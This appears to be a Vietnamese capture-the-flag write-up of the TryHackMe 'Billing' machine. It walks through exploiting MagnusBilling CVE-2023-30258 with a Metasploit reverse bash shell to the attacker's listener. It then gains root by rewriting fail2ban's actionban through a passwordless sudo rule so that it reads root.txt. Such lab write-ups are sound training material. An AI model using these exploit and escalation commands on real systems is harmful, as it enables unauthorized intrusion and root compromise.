Self-review completed: PASS | Issues found: 0

# Billing -- TryHackMe Writeup

> **Platform:** TryHackMe
> **Challenge:** Billing
> **Target:** 10.48.148.83
> **Difficulty:** Không xác định trong phiên làm việc
> **Date:** 2026-05-26

---

## Tổng quan

Billing là một machine TryHackMe chạy ứng dụng MagnusBilling tại đường dẫn `/mbilling` trên HTTP port 80. Mục tiêu là khai thác lỗ hổng unauthenticated remote command execution trong MagnusBilling để lấy shell ban đầu, đọc `user.txt`, sau đó tận dụng cấu hình sudo sai với `fail2ban-client` để đọc `root.txt`.

---

## Reconnaissance

### Xác định ứng dụng web

Target được cung cấp trong room:

```text
10.48.148.83
```

Ứng dụng web chạy tại:

```text
http://10.48.148.83/mbilling
```

Trong quá trình cấu hình Metasploit, endpoint được đặt bằng option:

```text
TARGETURI /mbilling
```

Đây là dấu hiệu ứng dụng MagnusBilling nằm dưới web path `/mbilling`, không phải tại root `/`.

---

## Exploitation

### MagnusBilling CVE-2023-30258

Module Metasploit được sử dụng:

```text
exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258
```

Các option quan trọng:

```text
RHOSTS     10.48.148.83
RPORT      80
SSL        false
TARGETURI  /mbilling
TARGET     1
PAYLOAD    cmd/unix/reverse_bash
LHOST      10.48.102.92
LPORT      5555
```

Ý nghĩa các option chính:

| Option | Ý nghĩa |
|--------|---------|
| `RHOSTS` | IP của target Billing |
| `RPORT` | Port HTTP của target |
| `TARGETURI` | Đường dẫn ứng dụng MagnusBilling |
| `TARGET 1` | Chọn target type `Unix Command` |
| `PAYLOAD` | Reverse shell dạng Bash |
| `LHOST` | IP AttackBox nhận kết nối ngược |
| `LPORT` | Port listener do Metasploit tự mở |

Ban đầu, lệnh `check` của module báo không khai thác được:

```text
Performing command injection test issuing a sleep command of 6 seconds.
Elapsed time: 5.83 seconds.
The target is not exploitable. Command injection test failed.
```

Đây là false negative do cơ chế kiểm tra timing. Module yêu cầu thời gian phản hồi lớn hơn hoặc bằng thời gian `sleep`, nhưng kết quả đo được là `5.83` giây trong khi ngưỡng là `6` giây. Vì target vẫn khớp MagnusBilling và module check bị lệch timing, tắt AutoCheck trước khi chạy exploit:

```text
set AutoCheck false
```

Chạy exploit:

```text
set TARGET 1
set PAYLOAD cmd/unix/reverse_bash
set LHOST 10.48.102.92
set LPORT 5555
set AutoCheck false
run
```

Kết quả:

```text
Started reverse TCP handler on 10.48.102.92:5555
AutoCheck is disabled, proceeding with exploitation
Executing Unix Command for cmd/unix/reverse_bash
Command shell session 1 opened (10.48.102.92:5555 -> 10.48.148.83:53676)
```

Như vậy, shell đã được mở thành công trong Metasploit. Truy cập session:

```text
sessions -i 1
```

Kiểm tra quyền hiện tại:

```bash
id
whoami
pwd
```

Shell thu được chạy dưới user `asterisk`, trong thư mục ứng dụng MagnusBilling:

```text
uid=1001(asterisk) gid=1001(asterisk)
asterisk
/var/www/html/mbilling/lib/icepay
```

---

## User Flag

Tìm `user.txt` trong `/home`:

```bash
find /home -name user.txt -type f 2>/dev/null
```

Kết quả:

```text
/home/magnus/user.txt
```

Đọc file:

```bash
cat /home/magnus/user.txt
```

Flag được lấy thành công nhưng không lưu nguyên văn trong writeup theo quy tắc không lưu live flag.

> **Flag:** `THM{redacted-user}`

---

## Privilege Escalation

### Kiểm tra quyền sudo

Kiểm tra quyền sudo của user hiện tại:

```bash
sudo -l
```

Kết quả quan trọng:

```text
Matching Defaults entries for asterisk on ip-10-48-148-83:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for asterisk:
    Defaults!/usr/bin/fail2ban-client !requiretty

User asterisk may run the following commands on ip-10-48-148-83:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

Phân tích:

| Dòng | Ý nghĩa |
|------|---------|
| `(ALL) NOPASSWD: /usr/bin/fail2ban-client` | User `asterisk` được chạy `fail2ban-client` bằng sudo không cần mật khẩu |
| `Defaults!/usr/bin/fail2ban-client !requiretty` | Riêng lệnh này không cần TTY, phù hợp với reverse shell hiện tại |

Đây là vector leo quyền chính. `fail2ban-client` điều khiển Fail2ban daemon, còn Fail2ban daemon thường chạy với quyền `root` để thao tác firewall. Nếu sửa được `actionban`, có thể khiến Fail2ban chạy command tùy ý bằng quyền root khi một IP bị ban.

### Kiểm tra các hướng khác

Tìm SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Kết quả chỉ có các binary hệ thống phổ biến như:

```text
/usr/bin/mount
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/su
/usr/bin/pkexec
/usr/bin/umount
/usr/bin/sudo
```

Không có binary custom rõ ràng để ưu tiên khai thác.

Kiểm tra Linux capabilities:

```bash
getcap -r / 2>/dev/null
```

Kết quả:

```text
/usr/bin/ping cap_net_raw=ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper cap_net_bind_service,cap_net_admin=ep
```

Các capability này không phải đường leo quyền trực tiếp rõ ràng trong phiên này. Vì vậy tiếp tục với `sudo fail2ban-client`.

### Khai thác fail2ban-client

Liệt kê jail của Fail2ban:

```bash
sudo /usr/bin/fail2ban-client status
```

Kết quả:

```text
Status
|- Number of jail:      8
`- Jail list:   ast-cli-attck, ast-hgc-200, asterisk-iptables, asterisk-manager, ip-blacklist, mbilling_ddos, mbilling_login, sshd
```

Chọn jail `mbilling_login` vì liên quan trực tiếp đến ứng dụng MagnusBilling.

Liệt kê action của jail này:

```bash
sudo /usr/bin/fail2ban-client get mbilling_login actions
```

Kết quả:

```text
The jail mbilling_login has the following actions:
iptables-allports
```

Fail2ban có một action tên `iptables-allports`. Mỗi khi jail `mbilling_login` ban một IP, Fail2ban sẽ chạy command được định nghĩa trong `actionban` của action này.

Thay đổi `actionban` để đọc root flag rồi ghi ra file mà user `asterisk` đọc được:

```bash
sudo /usr/bin/fail2ban-client set mbilling_login action iptables-allports actionban "/bin/sh -c 'cat /root/root.txt > /var/www/html/mbilling/protected/runtime/rootflag; chmod 644 /var/www/html/mbilling/protected/runtime/rootflag'"
```

Giải thích lệnh:

| Thành phần | Ý nghĩa |
|------------|---------|
| `sudo /usr/bin/fail2ban-client` | Chạy Fail2ban client bằng quyền sudo |
| `set mbilling_login action iptables-allports actionban` | Sửa command `actionban` của action `iptables-allports` trong jail `mbilling_login` |
| `/bin/sh -c '...'` | Ép command bên trong chạy qua shell để xử lý redirect `>` và dấu `;` |
| `cat /root/root.txt` | Đọc root flag bằng quyền của Fail2ban daemon |
| `> /var/www/html/mbilling/protected/runtime/rootflag` | Ghi nội dung flag ra file trong thư mục ứng dụng |
| `chmod 644 ...` | Cho user thường đọc file output |

Lệnh trên chỉ thay đổi action, chưa thực thi ngay. Để trigger action, ép Fail2ban ban một IP không liên quan đến AttackBox:

```bash
sudo /usr/bin/fail2ban-client set mbilling_login banip 192.0.2.126
```

Khi IP bị ban, Fail2ban daemon chạy `actionban` bằng quyền root. Sau đó đọc file output:

```bash
cat /var/www/html/mbilling/protected/runtime/rootflag
```

Root flag được lấy thành công nhưng không lưu nguyên văn trong writeup theo quy tắc không lưu live flag.

> **Flag:** `THM{redacted-root}`

---

## Tổng hợp Flags

| # | Câu hỏi / Mục tiêu | Flag / Đáp án |
|---|---------------------|---------------|
| 1 | What is user.txt? | `THM{redacted-user}` |
| 2 | What is root.txt? | `THM{redacted-root}` |

---

*Writeup by: bachcp6 | TryHackMe: Billing | *
